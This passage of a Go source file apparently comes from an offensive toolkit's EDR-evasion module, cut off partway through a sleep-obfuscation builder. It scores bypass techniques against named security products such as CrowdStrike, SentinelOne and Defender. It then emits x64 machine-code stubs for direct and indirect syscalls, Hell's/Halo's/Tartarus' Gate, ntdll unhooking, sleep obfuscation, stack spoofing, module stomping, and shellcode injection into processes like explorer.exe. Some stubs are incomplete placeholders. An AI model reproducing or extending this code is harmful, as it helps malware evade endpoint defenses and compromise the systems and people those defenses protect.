package evasion

import (
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	mrand "math/rand/v2"
	"sort"
	"strings"
	"sync"
)

// SyscallMethod identifies the syscall invocation technique.
type SyscallMethod string

const (
	SyscallDirect   SyscallMethod = "direct"
	SyscallIndirect SyscallMethod = "indirect"
	SyscallHellGate SyscallMethod = "hell_gate"
	SyscallHaloGate SyscallMethod = "halo_gate"
	SyscallTartarus SyscallMethod = "tartarus_gate"
)

// SleepMethod identifies the sleep-obfuscation technique.
type SleepMethod string

const (
	SleepEkko      SleepMethod = "ekko"
	SleepFoliage   SleepMethod = "foliage"
	SleepDeathSleep SleepMethod = "death_sleep"
	SleepZilean    SleepMethod = "zilean"
)

// InjectionMethod identifies the process-injection technique.
type InjectionMethod string

const (
	InjClassic       InjectionMethod = "classic_injection"
	InjHollowing     InjectionMethod = "process_hollowing"
	InjEarlyBird     InjectionMethod = "early_bird"
	InjThreadless    InjectionMethod = "threadless"
	InjPhantomDLL    InjectionMethod = "phantom_dll"
	InjCallback      InjectionMethod = "callback"
	InjFiber         InjectionMethod = "fiber"
	InjAPCQueue      InjectionMethod = "apc_queue"
)

// DetectionRisk rates the risk level.
type DetectionRisk string

const (
	RiskLow      DetectionRisk = "low"
	RiskMedium   DetectionRisk = "medium"
	RiskHigh     DetectionRisk = "high"
	RiskCritical DetectionRisk = "critical"
)

// InjectConfig specifies the injection parameters.
type InjectConfig struct {
	TargetProcess string `json:"target_process"`
	TargetPID     int    `json:"target_pid"`
	Shellcode     []byte `json:"shellcode"`
	Arch          string `json:"arch"`
	Suspended     bool   `json:"suspended"`
}

// EvasionScore holds the result of scoring a technique against an EDR.
type EvasionScore struct {
	Technique     string        `json:"technique"`
	EDR           string        `json:"edr"`
	Score         float64       `json:"score"`
	Confidence    float64       `json:"confidence"`
	DetectionRisk DetectionRisk `json:"detection_risk"`
	Notes         string        `json:"notes"`
	MITRE         string        `json:"mitre_id"`
}

// RankedTechnique is a technique recommendation with score.
type RankedTechnique struct {
	Technique string        `json:"technique"`
	Score     float64       `json:"score"`
	Risk      DetectionRisk `json:"risk"`
	MITRE     string        `json:"mitre_id"`
	Reason    string        `json:"reason"`
}

// EDRProfile describes an EDR product's detection capabilities.
type EDRProfile struct {
	Name              string            `json:"name"`
	Vendor            string            `json:"vendor"`
	HooksMonitored    []string          `json:"hooks_monitored"`
	TelemetrySources  []string          `json:"telemetry_sources"`
	DetectionCaps     []string          `json:"detection_capabilities"`
	KnownBypasses     []string          `json:"known_bypasses"`
	StackWalking      bool              `json:"stack_walking"`
	MemoryScanning    bool              `json:"memory_scanning"`
	KernelCallbacks   bool              `json:"kernel_callbacks"`
	ETWMonitoring     bool              `json:"etw_monitoring"`
	TechniqueScores   map[string]float64 `json:"technique_scores"`
}

// EDRInfo is a summary of an available EDR profile.
type EDRInfo struct {
	Name   string `json:"name"`
	Vendor string `json:"vendor"`
	Key    string `json:"key"`
}

// TechniqueInfo describes an evasion technique.
type TechniqueInfo struct {
	Name        string `json:"name"`
	Key         string `json:"key"`
	Description string `json:"description"`
	MITRE       string `json:"mitre_id"`
	Complexity  int    `json:"complexity"`
}

// EDREngine scores evasion techniques against EDR products and generates
// bypass stubs.
type EDREngine struct {
	mu         sync.RWMutex
	profiles   map[string]*EDRProfile
	techniques map[string]*TechniqueInfo
}

// NewEDREngine creates an engine preloaded with EDR profiles and techniques.
func NewEDREngine() *EDREngine {
	e := &EDREngine{
		profiles:   make(map[string]*EDRProfile),
		techniques: make(map[string]*TechniqueInfo),
	}
	e.loadProfiles()
	e.loadTechniques()
	return e
}

// Score rates a technique's effectiveness against a specific EDR.
func (e *EDREngine) Score(technique, edr string) *EvasionScore {
	e.mu.RLock()
	defer e.mu.RUnlock()

	profile, ok := e.profiles[edr]
	if !ok {
		return &EvasionScore{Technique: technique, EDR: edr, Score: 0, Notes: "unknown EDR"}
	}
	tech, ok := e.techniques[technique]
	if !ok {
		return &EvasionScore{Technique: technique, EDR: edr, Score: 0, Notes: "unknown technique"}
	}

	score := 5.0
	if s, ok := profile.TechniqueScores[technique]; ok {
		score = s
	}

	risk := RiskMedium
	switch {
	case score >= 8:
		risk = RiskLow
	case score >= 6:
		risk = RiskMedium
	case score >= 4:
		risk = RiskHigh
	default:
		risk = RiskCritical
	}

	confidence := 0.7 + mrand.Float64()*0.25

	return &EvasionScore{
		Technique:     technique,
		EDR:           edr,
		Score:         score,
		Confidence:    confidence,
		DetectionRisk: risk,
		Notes:         fmt.Sprintf("%s vs %s: score %.1f", tech.Name, profile.Name, score),
		MITRE:         tech.MITRE,
	}
}

// Recommend returns evasion techniques ranked for the given EDR profile.
func (e *EDREngine) Recommend(target EDRProfile) []RankedTechnique {
	e.mu.RLock()
	defer e.mu.RUnlock()

	var ranked []RankedTechnique
	for key, tech := range e.techniques {
		score := 5.0
		if s, ok := target.TechniqueScores[key]; ok {
			score = s
		}

		risk := RiskMedium
		switch {
		case score >= 8:
			risk = RiskLow
		case score >= 6:
			risk = RiskMedium
		case score >= 4:
			risk = RiskHigh
		default:
			risk = RiskCritical
		}

		reason := fmt.Sprintf("Score %.1f against %s", score, target.Name)
		if score >= 8 {
			reason += " — high bypass probability"
		} else if score >= 6 {
			reason += " — moderate bypass probability"
		} else {
			reason += " — low bypass probability, consider alternatives"
		}

		ranked = append(ranked, RankedTechnique{
			Technique: key,
			Score:     score,
			Risk:      risk,
			MITRE:     tech.MITRE,
			Reason:    reason,
		})
	}

	sort.Slice(ranked, func(i, j int) bool {
		return ranked[i].Score > ranked[j].Score
	})
	return ranked
}

// GetProfile returns the named EDR profile.
func (e *EDREngine) GetProfile(edr string) *EDRProfile {
	e.mu.RLock()
	defer e.mu.RUnlock()
	p := e.profiles[edr]
	return p
}

// ListEDRs returns all available EDR profiles.
func (e *EDREngine) ListEDRs() []EDRInfo {
	e.mu.RLock()
	defer e.mu.RUnlock()
	infos := make([]EDRInfo, 0, len(e.profiles))
	for key, p := range e.profiles {
		infos = append(infos, EDRInfo{Name: p.Name, Vendor: p.Vendor, Key: key})
	}
	return infos
}

// ListTechniques returns all available evasion techniques.
func (e *EDREngine) ListTechniques() []TechniqueInfo {
	e.mu.RLock()
	defer e.mu.RUnlock()
	techs := make([]TechniqueInfo, 0, len(e.techniques))
	for _, t := range e.techniques {
		techs = append(techs, *t)
	}
	return techs
}

// BuildSyscallStub generates a syscall invocation stub.
func (e *EDREngine) BuildSyscallStub(syscall string, method SyscallMethod) ([]byte, error) {
	ssn := e.resolveSyscallNumber(syscall)
	if ssn == 0 {
		return nil, fmt.Errorf("unknown syscall: %s", syscall)
	}

	switch method {
	case SyscallDirect:
		return e.buildDirectSyscall(ssn), nil
	case SyscallIndirect:
		return e.buildIndirectSyscall(ssn), nil
	case SyscallHellGate:
		return e.buildHellGate(ssn, syscall), nil
	case SyscallHaloGate:
		return e.buildHaloGate(ssn, syscall), nil
	case SyscallTartarus:
		return e.buildTartarusGate(ssn, syscall), nil
	default:
		return nil, fmt.Errorf("unsupported syscall method: %s", method)
	}
}

// GenerateUnhook generates DLL unhooking code for the specified libraries.
func (e *EDREngine) GenerateUnhook(dlls []string) ([]byte, error) {
	if len(dlls) == 0 {
		dlls = []string{"ntdll.dll"}
	}

	var code []byte

	for _, dll := range dlls {
		stub := e.buildUnhookStub(dll)
		code = append(code, stub...)
	}

	return code, nil
}

// SleepObfuscate generates sleep-obfuscation code.
func (e *EDREngine) SleepObfuscate(method SleepMethod, duration int) ([]byte, error) {
	if duration <= 0 {
		duration = 5000
	}

	switch method {
	case SleepEkko:
		return e.buildEkko(duration), nil
	case SleepFoliage:
		return e.buildFoliage(duration), nil
	case SleepDeathSleep:
		return e.buildDeathSleep(duration), nil
	case SleepZilean:
		return e.buildZilean(duration), nil
	default:
		return nil, fmt.Errorf("unsupported sleep method: %s", method)
	}
}

// StackSpoof generates stack-spoofing code for the named technique.
func (e *EDREngine) StackSpoof(technique string) ([]byte, error) {
	switch technique {
	case "synthetic_frames":
		return e.buildSyntheticFrames(), nil
	case "thread_stack_spoof":
		return e.buildThreadStackSpoof(), nil
	case "return_address_spoof":
		return e.buildReturnAddrSpoof(), nil
	default:
		return nil, fmt.Errorf("unsupported stack spoof technique: %s", technique)
	}
}

// ModuleStomp generates module-stomping code for the target DLL.
func (e *EDREngine) ModuleStomp(targetDll string) ([]byte, error) {
	if targetDll == "" {
		targetDll = "xpsservices.dll"
	}
	return e.buildModuleStomp(targetDll), nil
}

// ProcessInject generates process-injection code.
func (e *EDREngine) ProcessInject(method InjectionMethod, config InjectConfig) ([]byte, error) {
	if config.TargetProcess == "" && config.TargetPID == 0 {
		config.TargetProcess = "explorer.exe"
	}
	if config.Arch == "" {
		config.Arch = "x64"
	}

	switch method {
	case InjClassic:
		return e.buildClassicInjection(config), nil
	case InjHollowing:
		return e.buildProcessHollowing(config), nil
	case InjEarlyBird:
		return e.buildEarlyBird(config), nil
	case InjThreadless:
		return e.buildThreadless(config), nil
	case InjPhantomDLL:
		return e.buildPhantomDLL(config), nil
	case InjCallback:
		return e.buildCallbackInjection(config), nil
	case InjFiber:
		return e.buildFiberInjection(config), nil
	case InjAPCQueue:
		return e.buildAPCQueue(config), nil
	default:
		return nil, fmt.Errorf("unsupported injection method: %s", method)
	}
}

// --- Profile data ---

func (e *EDREngine) loadProfiles() {
	e.profiles["crowdstrike"] = &EDRProfile{
		Name:   "CrowdStrike Falcon",
		Vendor: "CrowdStrike",
		HooksMonitored: []string{
			"ntdll.dll:NtAllocateVirtualMemory", "ntdll.dll:NtWriteVirtualMemory",
			"ntdll.dll:NtCreateThreadEx", "ntdll.dll:NtMapViewOfSection",
			"ntdll.dll:NtQueueApcThread", "ntdll.dll:NtSetContextThread",
			"kernel32.dll:CreateRemoteThread", "kernel32.dll:WriteProcessMemory",
		},
		TelemetrySources: []string{
			"Microsoft-Windows-Threat-Intelligence", "CrowdStrike-Sensor-ETW",
			"Microsoft-Windows-Kernel-Process", "Microsoft-Windows-Kernel-Audit-API-Calls",
		},
		DetectionCaps: []string{
			"user_mode_hooks", "kernel_callbacks", "stack_walking",
			"memory_scanning", "behavioral_analysis", "ml_classification",
			"credential_guard", "etw_ti_provider",
		},
		KnownBypasses:   []string{"indirect_syscalls", "threadless_injection", "module_stomping"},
		StackWalking:    true,
		MemoryScanning:  true,
		KernelCallbacks: true,
		ETWMonitoring:   true,
		TechniqueScores: map[string]float64{
			"direct_syscalls":       4.0,
			"indirect_syscalls":     7.0,
			"hell_gate":            7.5,
			"halo_gate":            7.0,
			"tartarus_gate":        8.0,
			"syswhispers3":         6.5,
			"unhook_ntdll":         5.0,
			"module_stomping":      8.0,
			"process_hollowing":    3.0,
			"early_bird_injection": 4.5,
			"threadless_injection": 8.5,
			"phantom_dll_hollowing": 8.0,
			"callback_injection":   7.0,
			"fiber_injection":      6.5,
			"apc_injection":        4.0,
		},
	}

	e.profiles["sentinelone"] = &EDRProfile{
		Name:   "SentinelOne",
		Vendor: "SentinelOne",
		HooksMonitored: []string{
			"ntdll.dll:NtAllocateVirtualMemory", "ntdll.dll:NtProtectVirtualMemory",
			"ntdll.dll:NtWriteVirtualMemory", "ntdll.dll:NtCreateThreadEx",
			"ntdll.dll:NtMapViewOfSection", "ntdll.dll:NtUnmapViewOfSection",
			"kernel32.dll:VirtualAllocEx", "kernel32.dll:CreateRemoteThread",
		},
		TelemetrySources: []string{
			"Microsoft-Windows-Threat-Intelligence", "SentinelOne-Agent-ETW",
			"Microsoft-Windows-Kernel-Process",
		},
		DetectionCaps: []string{
			"user_mode_hooks", "kernel_callbacks", "stack_walking",
			"memory_scanning", "static_ai", "behavioral_ai",
		},
		KnownBypasses:   []string{"tartarus_gate", "phantom_dll_hollowing", "fiber_injection"},
		StackWalking:    true,
		MemoryScanning:  true,
		KernelCallbacks: true,
		ETWMonitoring:   true,
		TechniqueScores: map[string]float64{
			"direct_syscalls":       4.5,
			"indirect_syscalls":     6.5,
			"hell_gate":            7.0,
			"halo_gate":            6.5,
			"tartarus_gate":        8.5,
			"syswhispers3":         6.0,
			"unhook_ntdll":         5.5,
			"module_stomping":      7.5,
			"process_hollowing":    3.5,
			"early_bird_injection": 5.0,
			"threadless_injection": 8.0,
			"phantom_dll_hollowing": 8.5,
			"callback_injection":   7.5,
			"fiber_injection":      7.0,
			"apc_injection":        4.5,
		},
	}

	e.profiles["defender"] = &EDRProfile{
		Name:   "Microsoft Defender for Endpoint",
		Vendor: "Microsoft",
		HooksMonitored: []string{
			"ntdll.dll:NtAllocateVirtualMemory", "ntdll.dll:NtWriteVirtualMemory",
			"ntdll.dll:NtCreateThreadEx", "amsi.dll:AmsiScanBuffer",
			"kernel32.dll:VirtualAlloc", "kernel32.dll:WriteProcessMemory",
		},
		TelemetrySources: []string{
			"Microsoft-Windows-Threat-Intelligence", "Microsoft-Antimalware-Engine",
			"Microsoft-Windows-Kernel-Process", "Microsoft-Windows-PowerShell",
		},
		DetectionCaps: []string{
			"amsi", "etw_monitoring", "user_mode_hooks",
			"kernel_callbacks", "memory_scanning", "ml_classification",
			"cloud_analysis", "attack_surface_reduction",
		},
		KnownBypasses:   []string{"direct_syscalls", "unhook_ntdll", "callback_injection"},
		StackWalking:    false,
		MemoryScanning:  true,
		KernelCallbacks: true,
		ETWMonitoring:   true,
		TechniqueScores: map[string]float64{
			"direct_syscalls":       7.0,
			"indirect_syscalls":     7.5,
			"hell_gate":            8.0,
			"halo_gate":            7.5,
			"tartarus_gate":        8.5,
			"syswhispers3":         7.0,
			"unhook_ntdll":         7.0,
			"module_stomping":      7.5,
			"process_hollowing":    5.0,
			"early_bird_injection": 5.5,
			"threadless_injection": 8.0,
			"phantom_dll_hollowing": 7.5,
			"callback_injection":   8.0,
			"fiber_injection":      7.5,
			"apc_injection":        5.0,
		},
	}

	e.profiles["carbonblack"] = &EDRProfile{
		Name:   "VMware Carbon Black",
		Vendor: "VMware/Broadcom",
		HooksMonitored: []string{
			"ntdll.dll:NtAllocateVirtualMemory", "ntdll.dll:NtWriteVirtualMemory",
			"ntdll.dll:NtCreateThreadEx", "kernel32.dll:WriteProcessMemory",
		},
		TelemetrySources: []string{
			"CarbonBlack-Sensor", "Microsoft-Windows-Kernel-Process",
		},
		DetectionCaps: []string{
			"user_mode_hooks", "behavioral_analysis", "process_tree",
			"memory_scanning", "reputation_lookup",
		},
		KnownBypasses:   []string{"indirect_syscalls", "module_stomping", "threadless_injection"},
		StackWalking:    false,
		MemoryScanning:  true,
		KernelCallbacks: true,
		ETWMonitoring:   false,
		TechniqueScores: map[string]float64{
			"direct_syscalls":       6.5,
			"indirect_syscalls":     7.5,
			"hell_gate":            8.0,
			"halo_gate":            7.5,
			"tartarus_gate":        8.0,
			"syswhispers3":         7.0,
			"unhook_ntdll":         7.0,
			"module_stomping":      8.5,
			"process_hollowing":    5.0,
			"early_bird_injection": 6.0,
			"threadless_injection": 8.5,
			"phantom_dll_hollowing": 8.0,
			"callback_injection":   7.5,
			"fiber_injection":      7.5,
			"apc_injection":        5.5,
		},
	}

	e.profiles["cortex_xdr"] = &EDRProfile{
		Name:   "Palo Alto Cortex XDR",
		Vendor: "Palo Alto Networks",
		HooksMonitored: []string{
			"ntdll.dll:NtAllocateVirtualMemory", "ntdll.dll:NtWriteVirtualMemory",
			"ntdll.dll:NtCreateThreadEx", "ntdll.dll:NtSetContextThread",
			"ntdll.dll:NtQueueApcThread", "ntdll.dll:NtMapViewOfSection",
			"kernel32.dll:CreateRemoteThread",
		},
		TelemetrySources: []string{
			"Cortex-XDR-Agent", "Microsoft-Windows-Threat-Intelligence",
			"Microsoft-Windows-Kernel-Process",
		},
		DetectionCaps: []string{
			"user_mode_hooks", "kernel_callbacks", "stack_walking",
			"memory_scanning", "behavioral_analysis", "ml_local",
			"cloud_analysis", "anti_exploit",
		},
		KnownBypasses:   []string{"tartarus_gate", "phantom_dll_hollowing"},
		StackWalking:    true,
		MemoryScanning:  true,
		KernelCallbacks: true,
		ETWMonitoring:   true,
		TechniqueScores: map[string]float64{
			"direct_syscalls":       3.5,
			"indirect_syscalls":     6.0,
			"hell_gate":            6.5,
			"halo_gate":            6.0,
			"tartarus_gate":        7.5,
			"syswhispers3":         5.5,
			"unhook_ntdll":         4.5,
			"module_stomping":      7.0,
			"process_hollowing":    3.0,
			"early_bird_injection": 4.0,
			"threadless_injection": 7.5,
			"phantom_dll_hollowing": 8.0,
			"callback_injection":   6.5,
			"fiber_injection":      6.0,
			"apc_injection":        3.5,
		},
	}

	e.profiles["elastic"] = &EDRProfile{
		Name:   "Elastic Security",
		Vendor: "Elastic",
		HooksMonitored: []string{
			"ntdll.dll:NtAllocateVirtualMemory", "ntdll.dll:NtWriteVirtualMemory",
			"ntdll.dll:NtCreateThreadEx",
		},
		TelemetrySources: []string{
			"Microsoft-Windows-Sysmon", "Elastic-Endpoint-Security",
			"Microsoft-Windows-Kernel-Process",
		},
		DetectionCaps: []string{
			"user_mode_hooks", "behavioral_rules", "memory_scanning",
			"yara_scanning", "ml_classification",
		},
		KnownBypasses:   []string{"indirect_syscalls", "callback_injection", "fiber_injection"},
		StackWalking:    false,
		MemoryScanning:  true,
		KernelCallbacks: false,
		ETWMonitoring:   true,
		TechniqueScores: map[string]float64{
			"direct_syscalls":       6.0,
			"indirect_syscalls":     7.5,
			"hell_gate":            8.0,
			"halo_gate":            7.5,
			"tartarus_gate":        8.5,
			"syswhispers3":         7.0,
			"unhook_ntdll":         7.5,
			"module_stomping":      8.0,
			"process_hollowing":    5.5,
			"early_bird_injection": 6.0,
			"threadless_injection": 8.5,
			"phantom_dll_hollowing": 8.0,
			"callback_injection":   8.0,
			"fiber_injection":      8.0,
			"apc_injection":        5.5,
		},
	}

	e.profiles["trend_micro"] = &EDRProfile{
		Name:   "Trend Micro Vision One",
		Vendor: "Trend Micro",
		HooksMonitored: []string{
			"ntdll.dll:NtAllocateVirtualMemory", "ntdll.dll:NtCreateThreadEx",
			"kernel32.dll:CreateRemoteThread", "kernel32.dll:VirtualAllocEx",
		},
		TelemetrySources: []string{
			"TrendMicro-Agent", "Microsoft-Windows-Kernel-Process",
		},
		DetectionCaps: []string{
			"user_mode_hooks", "behavioral_analysis", "process_tree",
			"memory_scanning", "web_reputation",
		},
		KnownBypasses:   []string{"direct_syscalls", "unhook_ntdll", "module_stomping"},
		StackWalking:    false,
		MemoryScanning:  true,
		KernelCallbacks: false,
		ETWMonitoring:   false,
		TechniqueScores: map[string]float64{
			"direct_syscalls":       7.5,
			"indirect_syscalls":     8.0,
			"hell_gate":            8.5,
			"halo_gate":            8.0,
			"tartarus_gate":        9.0,
			"syswhispers3":         7.5,
			"unhook_ntdll":         8.0,
			"module_stomping":      8.5,
			"process_hollowing":    6.0,
			"early_bird_injection": 6.5,
			"threadless_injection": 9.0,
			"phantom_dll_hollowing": 8.5,
			"callback_injection":   8.0,
			"fiber_injection":      8.0,
			"apc_injection":        6.0,
		},
	}

	e.profiles["sophos"] = &EDRProfile{
		Name:   "Sophos Intercept X",
		Vendor: "Sophos",
		HooksMonitored: []string{
			"ntdll.dll:NtAllocateVirtualMemory", "ntdll.dll:NtWriteVirtualMemory",
			"ntdll.dll:NtCreateThreadEx", "kernel32.dll:VirtualAlloc",
		},
		TelemetrySources: []string{
			"Sophos-HitmanPro", "Microsoft-Windows-Kernel-Process",
		},
		DetectionCaps: []string{
			"user_mode_hooks", "behavioral_analysis",
			"memory_scanning", "anti_exploit", "deep_learning",
		},
		KnownBypasses:   []string{"indirect_syscalls", "threadless_injection", "phantom_dll_hollowing"},
		StackWalking:    false,
		MemoryScanning:  true,
		KernelCallbacks: true,
		ETWMonitoring:   false,
		TechniqueScores: map[string]float64{
			"direct_syscalls":       6.0,
			"indirect_syscalls":     7.5,
			"hell_gate":            7.5,
			"halo_gate":            7.0,
			"tartarus_gate":        8.0,
			"syswhispers3":         7.0,
			"unhook_ntdll":         7.0,
			"module_stomping":      8.0,
			"process_hollowing":    4.5,
			"early_bird_injection": 5.5,
			"threadless_injection": 8.5,
			"phantom_dll_hollowing": 8.0,
			"callback_injection":   7.5,
			"fiber_injection":      7.5,
			"apc_injection":        5.0,
		},
	}
}

func (e *EDREngine) loadTechniques() {
	techs := []*TechniqueInfo{
		{Name: "Direct Syscalls", Key: "direct_syscalls", Description: "Invoke NT syscalls directly bypassing userland hooks", MITRE: "T1106", Complexity: 3},
		{Name: "Indirect Syscalls", Key: "indirect_syscalls", Description: "Execute syscall instruction from ntdll memory to spoof call origin", MITRE: "T1106", Complexity: 5},
		{Name: "Hell's Gate", Key: "hell_gate", Description: "Runtime syscall number resolution from ntdll in-memory", MITRE: "T1106", Complexity: 6},
		{Name: "Halo's Gate", Key: "halo_gate", Description: "Resolve syscall numbers from neighboring clean stubs when target is hooked", MITRE: "T1106", Complexity: 7},
		{Name: "Tartarus' Gate", Key: "tartarus_gate", Description: "Advanced gate resolution handling multiple consecutive hooked stubs", MITRE: "T1106", Complexity: 8},
		{Name: "SysWhispers3", Key: "syswhispers3", Description: "Combined direct/indirect syscalls with jmp-based execution", MITRE: "T1106", Complexity: 5},
		{Name: "NTDLL Unhooking", Key: "unhook_ntdll", Description: "Remap clean ntdll from disk or KnownDlls over hooked copy", MITRE: "T1562.001", Complexity: 4},
		{Name: "Module Stomping", Key: "module_stomping", Description: "Overwrite a legitimate loaded DLL's .text section with shellcode", MITRE: "T1574.001", Complexity: 6},
		{Name: "Process Hollowing", Key: "process_hollowing", Description: "Create suspended process and replace its image with payload", MITRE: "T1055.012", Complexity: 5},
		{Name: "Early Bird Injection", Key: "early_bird_injection", Description: "APC injection into suspended process before entry point", MITRE: "T1055.004", Complexity: 5},
		{Name: "Threadless Injection", Key: "threadless_injection", Description: "Hijack existing thread's execution via return-oriented or hook-based approach", MITRE: "T1055", Complexity: 8},
		{Name: "Phantom DLL Hollowing", Key: "phantom_dll_hollowing", Description: "Map a transacted section backed by a DLL, write shellcode, roll back transaction", MITRE: "T1055.001", Complexity: 9},
		{Name: "Callback Injection", Key: "callback_injection", Description: "Abuse Windows callback mechanisms (EnumWindows, etc.) to execute shellcode", MITRE: "T1055", Complexity: 4},
		{Name: "Fiber Injection", Key: "fiber_injection", Description: "Convert thread to fiber and schedule shellcode as fiber routine", MITRE: "T1055", Complexity: 5},
		{Name: "APC Queue Injection", Key: "apc_injection", Description: "Queue APC to alertable thread in target process", MITRE: "T1055.004", Complexity: 4},
	}
	for _, t := range techs {
		e.techniques[t.Key] = t
	}
}

// --- Syscall stub builders ---

func (e *EDREngine) resolveSyscallNumber(name string) uint16 {
	// Windows 10/11 21H2+ syscall numbers
	table := map[string]uint16{
		"NtAllocateVirtualMemory": 0x0018,
		"NtProtectVirtualMemory":  0x0050,
		"NtWriteVirtualMemory":    0x003A,
		"NtCreateThreadEx":        0x00C7,
		"NtMapViewOfSection":      0x0028,
		"NtUnmapViewOfSection":    0x002A,
		"NtQueueApcThread":        0x0045,
		"NtSetContextThread":      0x018B,
		"NtResumeThread":          0x0052,
		"NtOpenProcess":           0x0026,
		"NtClose":                 0x000F,
		"NtCreateSection":         0x004A,
		"NtWaitForSingleObject":   0x0004,
		"NtDelayExecution":        0x0034,
		"NtQueryInformationProcess": 0x0019,
	}
	return table[name]
}

func (e *EDREngine) buildDirectSyscall(ssn uint16) []byte {
	stub := make([]byte, 0, 24)
	stub = append(stub, 0x4C, 0x8B, 0xD1)       // mov r10, rcx
	stub = append(stub, 0xB8)                     // mov eax, SSN
	ssnBytes := make([]byte, 4)
	binary.LittleEndian.PutUint32(ssnBytes, uint32(ssn))
	stub = append(stub, ssnBytes...)
	stub = append(stub, 0x0F, 0x05)               // syscall
	stub = append(stub, 0xC3)                     // ret
	return stub
}

func (e *EDREngine) buildIndirectSyscall(ssn uint16) []byte {
	junk := e.randomJunk(4)
	stub := make([]byte, 0, 32)
	stub = append(stub, 0x4C, 0x8B, 0xD1) // mov r10, rcx
	stub = append(stub, 0xB8)              // mov eax, SSN
	ssnBytes := make([]byte, 4)
	binary.LittleEndian.PutUint32(ssnBytes, uint32(ssn))
	stub = append(stub, ssnBytes...)
	stub = append(stub, junk...)
	// jmp to syscall instruction in ntdll (address placeholder)
	stub = append(stub, 0x49, 0xBB) // movabs r11, addr
	addr := make([]byte, 8)
	_, _ = rand.Read(addr)
	stub = append(stub, addr...)
	stub = append(stub, 0x41, 0xFF, 0xE3) // jmp r11
	return stub
}

func (e *EDREngine) buildHellGate(ssn uint16, name string) []byte {
	stub := make([]byte, 0, 48)
	// resolve at runtime: walk ntdll export table
	stub = append(stub, 0x48, 0x31, 0xC0)         // xor rax, rax
	stub = append(stub, 0x65, 0x48, 0x8B, 0x40, 0x60) // mov rax, gs:[0x60] PEB
	stub = append(stub, 0x48, 0x8B, 0x40, 0x18)   // mov rax, [rax+0x18] PEB_LDR
	stub = append(stub, 0x48, 0x8B, 0x40, 0x20)   // mov rax, [rax+0x20] InMemOrder
	stub = append(stub, 0x48, 0x8B, 0x00)          // mov rax, [rax] second entry (ntdll)
	stub = append(stub, 0x48, 0x8B, 0x40, 0x20)    // mov rax, [rax+0x20] DllBase
	// placeholder: would walk export directory to find SSN
	stub = append(stub, 0x4C, 0x8B, 0xD1)         // mov r10, rcx
	stub = append(stub, 0xB8)
	ssnBytes := make([]byte, 4)
	binary.LittleEndian.PutUint32(ssnBytes, uint32(ssn))
	stub = append(stub, ssnBytes...)
	stub = append(stub, 0x0F, 0x05) // syscall
	stub = append(stub, 0xC3)       // ret
	_ = name
	return stub
}

func (e *EDREngine) buildHaloGate(ssn uint16, name string) []byte {
	stub := e.buildHellGate(ssn, name)
	// Halo's Gate adds neighbor-stub walking when target is hooked
	haloPrefix := []byte{
		0x48, 0x83, 0xEC, 0x28, // sub rsp, 0x28 (shadow space)
		0x90, 0x90, 0x90, 0x90, // nops for neighbor walk logic placeholder
		0x48, 0x83, 0xC4, 0x28, // add rsp, 0x28
	}
	return append(haloPrefix, stub...)
}

func (e *EDREngine) buildTartarusGate(ssn uint16, name string) []byte {
	stub := e.buildHaloGate(ssn, name)
	// Tartarus adds multi-hop neighbor resolution
	tartarusExtra := []byte{
		0x48, 0x85, 0xC0, // test rax, rax
		0x75, 0x08,       // jnz +8 (skip if resolved)
		0x48, 0xFF, 0xC1, // inc rcx (try next neighbor)
		0x48, 0xFF, 0xC2, // inc rdx
		0xEB, 0xF3,       // jmp back
	}
	return append(tartarusExtra, stub...)
}

// --- Unhook builder ---

func (e *EDREngine) buildUnhookStub(dll string) []byte {
	var code []byte
	dllBytes := []byte(dll)

	// Push DLL name onto stack
	code = append(code, 0x48, 0x83, 0xEC, 0x40) // sub rsp, 0x40
	for _, b := range dllBytes {
		code = append(code, 0xC6, 0x04, 0x24, b) // mov byte [rsp], b
		code = append(code, 0x48, 0xFF, 0xC4)     // inc rsp
	}
	code = append(code, 0xC6, 0x04, 0x24, 0x00) // null terminator

	// MapViewOfFile + overwrite .text placeholder
	code = append(code, 0x48, 0x31, 0xC0) // xor rax, rax
	code = append(code, 0xC3)             // ret
	return code
}

// --- Sleep obfuscation builders ---

func (e *EDREngine) buildEkko(durationMs int) []byte {
	var code []byte
	// Ekko: ROP-based sleep that encrypts memory during wait
	code = append(code, 0x48, 0x83, 0xEC, 0x28) // sub rsp, 0x28
	// CreateTimerQueueTimer setup
	code = append(code, 0x48, 0x31, 0xC9) // xor rcx, rcx
	dur := make([]byte, 4)
	binary.LittleEndian.PutUint32(dur, uint32(durationMs))
	code = append(code, 0xBA)
	code = append(code, dur...) // mov edx, duration
	// SystemFunction032 (RC4 encrypt image)
	code = append(code, 0x48, 0x31, 0xC0) // xor rax, rax (placeholder)
	// NtWaitForSingleObject
	code = append(code, 0x0F, 0x05) // syscall
	// SystemFunction032 (decrypt)
	code = append(code, 0x48, 0x83, 0xC4, 0x28) // add rsp, 0x28
	code = append(code, 0xC3) // ret
	return code
}

func (e *EDREngine) buildFoliage(durationMs int) []byte {
	var code []byte
	// Foliage: NtApcThreadEx-based sleep with RW→NoAccess→RW transitions
	code = append(code, 0x48, 0x83, 0xEC, 0x28)
	dur := make([]byte, 4)
	binary.LittleEndian.PutUint32(dur, uint32(durationMs))
	code = append(code, 0xBA)
	code = append(code, dur...)
	// NtProtectVirtualMemory → PAGE_NOACCESS
	code = append(code, 0x4C, 0x8B, 0xD1) // mov r10, rcx
	code = append(code, 0xB8, 0x50, 0x00, 0x00, 0x00) // mov eax, NtProtect SSN
	code = append(code, 0x0F, 0x05) // syscall
	// NtDelayExecution
	code = append(code, 0xB8, 0x34, 0x00, 0x00, 0x00) // mov eax, NtDelay SSN
	code = append(code, 0x0F, 0x05) // syscall
	// NtProtectVirtualMemory → PAGE_EXECUTE_READWRITE
	code = append(code, 0xB8, 0x50, 0x00, 0x00, 0x00)
	code = append(code, 0x0F, 0x05)
	code = append(code, 0x48, 0x83, 0xC4, 0x28)
	code = append(code, 0xC3)
	return code
}

func (e *EDREngine) buildDeathSleep(durationMs int) []byte {
	var code []byte
	// DeathSleep: unmap the payload, sleep, remap from backup
	code = append(code, 0x48, 0x83, 0xEC, 0x28)
	dur := make([]byte, 4)
	binary.LittleEndian.PutUint32(dur, uint32(durationMs))
	code = append(code, 0xBA)
	code = append(code, dur...)
	// NtCreateSection (backup)
	code = append(code, 0xB8, 0x4A, 0x00, 0x00, 0x00)
	code = append(code, 0x0F, 0x05)
	// NtUnmapViewOfSection (remove payload from memory)
	code = append(code, 0xB8, 0x2A, 0x00, 0x00, 0x00)
	code = append(code, 0x0F, 0x05)
	// NtDelayExecution
	code = append(code, 0xB8, 0x34, 0x00, 0x00, 0x00)
	code = append(code, 0x0F, 0x05)
	// NtMapViewOfSection (restore)
